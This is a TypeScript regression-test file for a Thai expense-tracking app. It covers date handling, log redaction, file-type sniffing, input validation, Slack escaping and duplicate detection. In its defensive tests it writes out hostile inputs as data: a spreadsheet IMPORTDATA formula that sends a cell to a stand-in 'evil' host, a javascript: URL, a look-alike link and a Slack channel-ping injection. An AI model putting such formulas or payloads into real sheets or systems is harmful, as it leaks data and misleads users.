/**
 * Regression tests for the defects found in the QA round (docs/qa/03-test-report.md).
 * Each block names the defect it guards.
 */
import { describe, it, expect } from "vitest";
import { bangkokIsoDate, formatThaiMonthLabel, isMonthTabName } from "../month";
import { redactSecrets } from "../log";
import { sniffMime, isServableMime } from "../fileType";
import { isDriveFileLink } from "../sheetValues";
import { parseExpenseInput } from "../expenseInput";
import { escapeSlackText } from "../slack";
import { findDuplicateExpense } from "../duplicateCheck";
import type { ExpenseRow } from "../sheets";

describe("D-07 dates follow Bangkok time, not the server's UTC clock", () => {
  it("01:30 on 1 Dec in Bangkok is still 30 Nov in UTC — the app must say December", () => {
    const instant = new Date("2026-11-30T18:30:00Z"); // = 2026-12-01 01:30 Asia/Bangkok
    expect(bangkokIsoDate(instant)).toBe("2026-12-01");
    expect(formatThaiMonthLabel(instant)).toBe("2569-12 ธันวาคม");
  });
});

describe("D-02 month tab names are validated exactly", () => {
  it("accepts real month tabs", () => {
    expect(isMonthTabName("2569-12 ธันวาคม")).toBe(true);
    expect(isMonthTabName("2570-01 มกราคม")).toBe(true);
  });
  it("rejects look-alikes that used to pass the prefix check", () => {
    for (const bad of ["2569-12 x'", "2569-13 junk", "2569-12 มกราคม", "3112-12 ธันวาคม", "2569-00 x", "Expense Tracking"]) {
      expect(isMonthTabName(bad)).toBe(false);
    }
  });
});

describe("D-06 logs never carry keys or national ID numbers", () => {
  it("masks API keys, tokens and 13-digit IDs", () => {
    const out = redactSecrets("failed ?key=AIzaSyA1234567890abcdef token=ya29.secret id 1234567890123 and 1-2345-67890-12-3");
    expect(out).not.toMatch(/AIzaSy|ya29|1234567890123|1-2345-67890-12-3/);
  });
});

describe("D-03 file types come from the bytes", () => {
  it("recognises JPEG/PNG/PDF signatures and nothing else", () => {
    expect(sniffMime(new Uint8Array([0xff, 0xd8, 0xff, 0xe0]))).toBe("image/jpeg");
    expect(sniffMime(new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]))).toBe("image/png");
    expect(sniffMime(new TextEncoder().encode("%PDF-1.7"))).toBe("application/pdf");
    expect(sniffMime(new TextEncoder().encode("<html><script>"))).toBeNull();
  });
  it("the drive-file proxy only serves receipt types", () => {
    expect(isServableMime("image/png")).toBe(true);
    expect(isServableMime("text/html")).toBe(false);
    expect(isServableMime("image/svg+xml")).toBe(false);
  });
});

describe("D-01 receipt links must be Drive links", () => {
  it("accepts a Drive view link and rejects formulas or other hosts", () => {
    expect(isDriveFileLink("https://drive.google.com/file/d/1AbC_d-E/view?usp=drivesdk")).toBe(true);
    expect(isDriveFileLink('=IMPORTDATA("https://evil/?d="&A1)')).toBe(false);
    expect(isDriveFileLink("https://evil.example/drive.google.com/x")).toBe(false);
    expect(isDriveFileLink("javascript:alert(1)")).toBe(false);
  });
});

describe("D-08 amounts are validated as money", () => {
  const base = {
    fundType: "เงินสดย่อย", documentType: "ใบเสร็จรับเงิน", documentNumber: "1", billDate: "2026-12-01",
    supplierNameTh: "ร้าน", expenseDetail: "x", odooCategory: "c",
  };
  it("rejects negative parts, totals that don't add up, hex/exponent strings and absurd totals", () => {
    expect(parseExpenseInput({ ...base, amountBeforeVat: -900, vatAmount: 1000, grandTotal: 100 }).ok).toBe(false);
    expect(parseExpenseInput({ ...base, amountBeforeVat: 100, vatAmount: 7, grandTotal: 150 }).ok).toBe(false);
    expect(parseExpenseInput({ ...base, hasVat: false, grandTotal: "0x10" }).ok).toBe(false);
    expect(parseExpenseInput({ ...base, hasVat: false, grandTotal: "1e308" }).ok).toBe(false);
    expect(parseExpenseInput({ ...base, hasVat: false, grandTotal: 50_000_000 }).ok).toBe(false);
  });
  it("still accepts a normal VAT bill, comma-formatted amounts and 1 baht of rounding", () => {
    expect(parseExpenseInput({ ...base, amountBeforeVat: 1000, vatAmount: 70, grandTotal: 1070 }).ok).toBe(true);
    expect(parseExpenseInput({ ...base, amountBeforeVat: "1,000.00", vatAmount: "70", grandTotal: "1,070.50" }).ok).toBe(true);
  });
  it("rejects over-long text", () => {
    expect(parseExpenseInput({ ...base, hasVat: false, grandTotal: 10, expenseDetail: "ก".repeat(501) }).ok).toBe(false);
  });
});

describe("D-12 bug reports can't ping the channel or disguise links in Slack", () => {
  it("escapes Slack control characters", () => {
    expect(escapeSlackText("<!channel> <https://evil|ดูภาพ> & co")).toBe("&lt;!channel&gt; &lt;https://evil|ดูภาพ&gt; &amp; co");
  });
});

describe("D-11 duplicate check sees through spacing and look-alike characters", () => {
  const row = { status: "รอตรวจ", supplierNameTh: "ร้าน ป้าแดง", grandTotal: 3500, billDate: "2026-12-03" } as ExpenseRow;
  it("treats extra/zero-width/non-breaking spaces and full-width letters as the same vendor", () => {
    for (const name of ["ร้าน  ป้าแดง", "ร้าน ป้าแดง", "ร้าน ป้า​แดง", " ร้าน ป้าแดง "]) {
      expect(findDuplicateExpense([row], { supplierNameTh: name, grandTotal: 3500, billDate: "2026-12-03" })).not.toBeNull();
    }
    const latin = { ...row, supplierNameTh: "CP ALL" } as ExpenseRow;
    expect(findDuplicateExpense([latin], { supplierNameTh: "ＣＰ　ＡＬＬ", grandTotal: 3500, billDate: "2026-12-03" })).not.toBeNull();
  });
  it("compares amounts in satang, so float noise doesn't hide a duplicate", () => {
    const r = { ...row, grandTotal: 0.1 + 0.2 } as ExpenseRow;
    expect(findDuplicateExpense([r], { supplierNameTh: "ร้าน ป้าแดง", grandTotal: 0.3, billDate: "2026-12-03" })).not.toBeNull();
  });
});

import { numberToThaiBahtText } from "../thaiBahtText";

describe("D-14 baht text edge cases", () => {
  it("reads a lone 1 after a ล้าน group as เอ็ด", () => {
    expect(numberToThaiBahtText(1_000_001)).toBe("หนึ่งล้านเอ็ดบาทถ้วน");
    expect(numberToThaiBahtText(2_000_001.25)).toBe("สองล้านเอ็ดบาทยี่สิบห้าสตางค์");
  });
  it("still reads 1 baht and 1,000,000 normally", () => {
    expect(numberToThaiBahtText(1)).toBe("หนึ่งบาทถ้วน");
    expect(numberToThaiBahtText(1_000_000)).toBe("หนึ่งล้านบาทถ้วน");
    expect(numberToThaiBahtText(1_000_010)).toBe("หนึ่งล้านสิบบาทถ้วน");
  });
  it("reads satang-only amounts without ศูนย์บาท", () => {
    expect(numberToThaiBahtText(0.5)).toBe("ห้าสิบสตางค์");
    expect(numberToThaiBahtText(0.01)).toBe("หนึ่งสตางค์");
    expect(numberToThaiBahtText(0)).toBe("ศูนย์บาทถ้วน");
  });
});
